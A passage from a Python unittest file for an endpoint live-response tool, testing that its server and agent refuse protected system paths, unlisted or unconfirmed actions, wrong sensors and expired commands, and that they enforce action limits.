        with self.assertRaisesRegex(ResponseExecutionError, "system"):
            self.create(policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/etc/shadow", "sha256": SHA}, "q-key-0000000001")

    def test_limits_are_shared_across_action_types(self):
        for index in range(20):
            self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": f"svc{index}.service"}, f"cap-key-{index:08d}")
        with self.assertRaisesRegex(ResponseExecutionError, "maximum number"):
            self.create(policy.KILL_PROCESS, kill_payload(), "cap-key-over-0001")


class ServerPolicyTests(unittest.TestCase):
    def sensor(self):
        return SimpleNamespace(id=SENSOR, status="active", revoked_at=None)

    def test_only_listed_actions_are_offered_and_confirmation_is_exact(self):
        from integrations import native_response
        with patch.dict(os.environ, {"SATARK_LIVE_RESPONSE_ACTIONS": "native.block_ip"}, clear=False):
            self.assertEqual(native_response.configured_actions(), ["native.block_ip"])
        with patch.dict(os.environ, {"SATARK_LIVE_RESPONSE_ACTIONS": "native.kill_process,native.stop_service,bogus",
                                     "SATARK_ENABLE_LIVE_RESPONSE": "true"}, clear=False):
            self.assertEqual(native_response.configured_actions(), [policy.KILL_PROCESS, policy.STOP_SERVICE])
            with self.assertRaisesRegex(native_response.NativeResponseError, "CONFIRM KILL_PROCESS"):
                native_response.preflight_live_response(policy.KILL_PROCESS, self.sensor(), kill_payload(), "yes")
            target = native_response.preflight_live_response(
                policy.KILL_PROCESS, self.sensor(), kill_payload(), f"CONFIRM KILL_PROCESS {SENSOR} 4242:987654")
            self.assertEqual(target, "4242:987654")
            with self.assertRaisesRegex(native_response.NativeResponseError, "not enabled"):
                native_response.preflight_live_response(
                    policy.QUARANTINE_FILE, self.sensor(), {"sensor_id": SENSOR, "path": "/tmp/x", "sha256": SHA}, "")


class AgentTests(unittest.TestCase):
    def command(self, **overrides):
        value = {"command_id": str(uuid.uuid4()), "approval_id": str(uuid.uuid4()), "sensor_id": SENSOR,
                 "action": policy.STOP_SERVICE, "target": SENSOR,
                 "payload": {"sensor_id": SENSOR, "unit": "miner.service"},
                 "expires_at": (datetime.now(timezone.utc) + timedelta(minutes=5)).isoformat()}
        value.update(overrides)
        return value

    def test_bad_payload_wrong_sensor_and_expiry_fail_without_contacting_the_daemon(self):
        import firstlight_native_agent as agent
        with patch.object(agent.socket, "socket") as opened:
            self.assertEqual(agent._execute_native_command(self.command(payload={"sensor_id": SENSOR, "unit": "sshd.service"}), SENSOR)["status"], "failed")
            other = "55555555-5555-4555-8555-555555555555"
            self.assertEqual(agent._execute_endpoint_action(self.command(payload={"sensor_id": other, "unit": "miner.service"}), SENSOR)["status"], "failed")
            expired = (datetime.now(timezone.utc) - timedelta(minutes=1)).isoformat()
            self.assertEqual(agent._execute_native_command(self.command(expires_at=expired), SENSOR)["status"], "failed")
            opened.assert_not_called()

    @unittest.skipUnless(hasattr(socket, "AF_UNIX") and os.name != "nt", "needs AF_UNIX")
    def test_mismatched_daemon_result_is_unknown(self):
        import firstlight_native_agent as agent
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, "s.sock")
            server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            server.bind(path)
            server.listen(1)
            command = self.command()

            def reply(unit):
                conn, _ = server.accept()
                with conn:
                    conn.recv(8192)
                    conn.sendall(json.dumps({"status": "applied", "command_id": command["command_id"],
                                             "action": policy.STOP_SERVICE, "unit": unit, "detail": "ok"}).encode() + b"\n")
            for unit, expected in (("other.service", "unknown"), ("miner.service", "applied")):
                thread = threading.Thread(target=reply, args=(unit,))
                thread.start()
                result = agent._execute_endpoint_action(command, SENSOR, socket_path=path)
                thread.join(5)
                self.assertEqual(result["status"], expected, unit)
            server.close()


if __name__ == "__main__":
    unittest.main()
